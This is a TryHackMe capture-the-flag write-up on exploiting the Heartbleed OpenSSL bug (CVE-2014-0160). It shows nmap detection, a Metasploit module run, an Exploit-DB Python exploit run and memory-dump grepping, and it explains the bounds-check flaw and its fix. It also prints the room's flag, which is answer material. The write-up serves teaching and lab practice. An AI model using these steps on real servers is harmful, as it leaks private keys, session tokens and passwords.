---
tags:
  - CTF
  - TryHackMe
  - writeup
  - heartbleed
  - cve-2014-0160
  - openssl
  - ssl
  - tls
  - memory-leak
  - metasploit
  - nmap
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "THM{sSl-Is-BaD}"
---

# HeartBleed — TryHackMe

---

## Summary

A hands-on exploitation of CVE-2014-0160 (Heartbleed), one of the most significant vulnerabilities in internet history. The target runs HTTPS on nginx with a vulnerable OpenSSL version (1.0.1 to 1.0.1f). Nmap's `ssl-heartbleed` script confirms the vulnerability. Metasploit's `auxiliary/scanner/ssl/openssl_heartbleed` module sends a malformed TLS heartbeat request that tricks the server into returning up to 64KB of adjacent memory, which contains the flag along with other leaked data. No authentication or special access required.

---

## Flags

| Flag | Value |
|------|-------|
| Flag | `THM{sSl-Is-BaD}` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp  open  ssh      OpenSSH 7.4
111/tcp open  rpcbind  2-4
443/tcp open  ssl/http nginx 1.15.7
```

The HTTPS certificate shows `commonName=localhost`, `organizationName=TryHackMe`.

### Vulnerability Scan

```bash
nmap --script ssl-heartbleed -p 443 <TARGET_IP>
```

```
| ssl-heartbleed:
|   VULNERABLE:
|   The Heartbleed Bug is a serious vulnerability in the popular OpenSSL
|   cryptographic software library.
|     State: VULNERABLE
|     Risk factor: High
|     OpenSSL versions 1.0.1 and 1.0.2-beta releases (including 1.0.1f
|     and 1.0.2-beta1) of OpenSSL are affected by the Heartbleed bug.
|   References:
|     https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-0160
```

> [!tip] **Nmap Vuln Scripts for Quick Confirmation**
> `nmap --script vuln` or the targeted `--script ssl-heartbleed` script immediately confirms whether a host is vulnerable. In real-world assessments, this is the fastest way to check before deploying a full exploit.

---

## Step 1 — Understanding the Vulnerability

Heartbleed exploits a missing bounds check in OpenSSL's TLS Heartbeat Extension implementation. The heartbeat protocol works like a ping: the client sends a small payload and a declared length, and the server echoes it back. The bug: the server trusts the declared length without checking it against the actual payload size.

**Normal heartbeat:**
```
Client → Server: "HELLO" (length: 5)
Server → Client: "HELLO" (echoes 5 bytes)
```

**Heartbleed exploit:**
```
Client → Server: "HELLO" (length: 16384)
Server → Client: "HELLO" + 16379 bytes of adjacent server memory
```

The server reads past the end of the payload buffer into adjacent memory, returning whatever data happens to be there: private keys, session tokens, passwords, plaintext content from other users' requests.

---

## Step 2 — Exploiting with Metasploit

```bash
msfconsole -q
msf6> use auxiliary/scanner/ssl/openssl_heartbleed
msf6> set RHOSTS <TARGET_IP>
msf6> set RPORT 443
msf6> set VERBOSE true
msf6> run
```

```
[*] <TARGET_IP>:443 - Leaking heartbeat response #1
[*] <TARGET_IP>:443 - Sending Client Hello...
[*] <TARGET_IP>:443 - Leaking heartbeat response #2
...
```

The module dumps leaked memory to the console (with `VERBOSE true`) and saves it to a loot file under `~/.msf4/loot/`.

### Extracting the Flag

The flag is visible in the leaked memory output. If the dump is large, use grep:

```bash
cat ~/.msf4/loot/<loot_file>.bin > heartbleed_dump.txt
cat heartbleed_dump.txt | grep -a "THM{"
# THM{sSl-Is-BaD}
```

> [!note] **Multiple Runs May Be Needed**
> Heartbleed leaks whatever happens to be in adjacent memory at that moment. The contents change with each request. If the flag doesn't appear on the first run, execute the module again. Each run leaks a different ~64KB chunk of server memory.

---

## Step 3 — Alternative: Python Exploit

The exploit is also available on Exploit-DB:

```bash
searchsploit heartbleed
# OpenSSL 1.0.1f TLS Heartbeat Extension - Memory Disclosure
searchsploit -m 32764
dos2unix 32764.py    # Fix line endings if needed
python2 32764.py <TARGET_IP> -p 443
```

The Python script sends the malformed heartbeat and dumps the response. Scan through the output for the flag.

---

## Attack Chain Summary

```
Port 443 HTTPS (nginx + OpenSSL 1.0.1f)
  → nmap --script ssl-heartbleed confirms CVE-2014-0160
  → Metasploit auxiliary/scanner/ssl/openssl_heartbleed
  → Malformed heartbeat leaks ~64KB server memory
  → Flag visible in leaked memory dump
```

---

## Key Concepts

**Heartbleed (CVE-2014-0160)**

Heartbleed is a buffer over-read vulnerability in OpenSSL versions 1.0.1 through 1.0.1f, disclosed April 7, 2014. The bug is in the TLS Heartbeat Extension (RFC 6520) implementation. The vulnerable C code in `t1_lib.c` copies `payload_length` bytes from the received heartbeat message into the response without verifying that `payload_length` matches the actual data received. This is a single missing bounds check: `memcpy(bp, pl, payload)` where `payload` is attacker-controlled and can be up to 65,535 bytes. The fix was adding: `if (payload + padding > s->s3->rrec.length) return 0;`

**Impact in the Real World**

When Heartbleed was disclosed, an estimated 17% of all SSL-enabled web servers (roughly 500,000 servers) were vulnerable. Attackers could extract TLS private keys (compromising all past and future encrypted traffic if PFS wasn't used), session cookies, credentials in transit, and any other data in the process memory. Major services affected included Yahoo, Imgur, and the Canada Revenue Agency (which had 900 SINs stolen). The vulnerability existed for over two years before discovery.

**Why This Matters for CISSP**

Heartbleed is a textbook example for multiple CISSP domains: D3 (cryptographic failures from implementation bugs, not algorithm weakness), D7 (patch management and vulnerability response), and D8 (software development security and bounds checking). The vulnerability demonstrates that encryption strength is irrelevant if the implementation has memory safety bugs. It also drove industry adoption of Perfect Forward Secrecy (PFS) and increased focus on memory-safe languages.

---

## Lessons Learned

1. **Encryption is only as strong as its implementation.** Heartbleed didn't break TLS cryptography. It exploited a C programming error (missing bounds check) in the library implementing TLS. The algorithm was fine; the code was not. This is why implementation review and memory-safe languages matter.

2. **A single missing bounds check can compromise millions of servers.** The entire Heartbleed vulnerability comes down to one missing `if` statement that should have validated the declared payload length against the actual data length. Code review and static analysis tools catch these classes of bugs.

3. **Nmap scripts are your first-pass vulnerability scanner.** `--script ssl-heartbleed` gives you a definitive yes/no in seconds without needing Metasploit. In assessments, nmap NSE scripts are often sufficient for vulnerability confirmation before moving to exploitation.

4. **Memory leaks are non-deterministic.** Each Heartbleed exploitation returns different memory contents. The flag (or credential, or private key) may not appear on the first attempt. Real-world attackers automate repeated requests to harvest as much data as possible.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and `ssl-heartbleed` NSE script |
| Metasploit (`auxiliary/scanner/ssl/openssl_heartbleed`) | Heartbleed exploitation and memory dumping |
| `searchsploit` | Exploit-DB lookup (alternative Python exploit) |
| `grep -a` | Flag extraction from binary memory dump |

---

*TryHackMe — HeartBleed | Pwned*
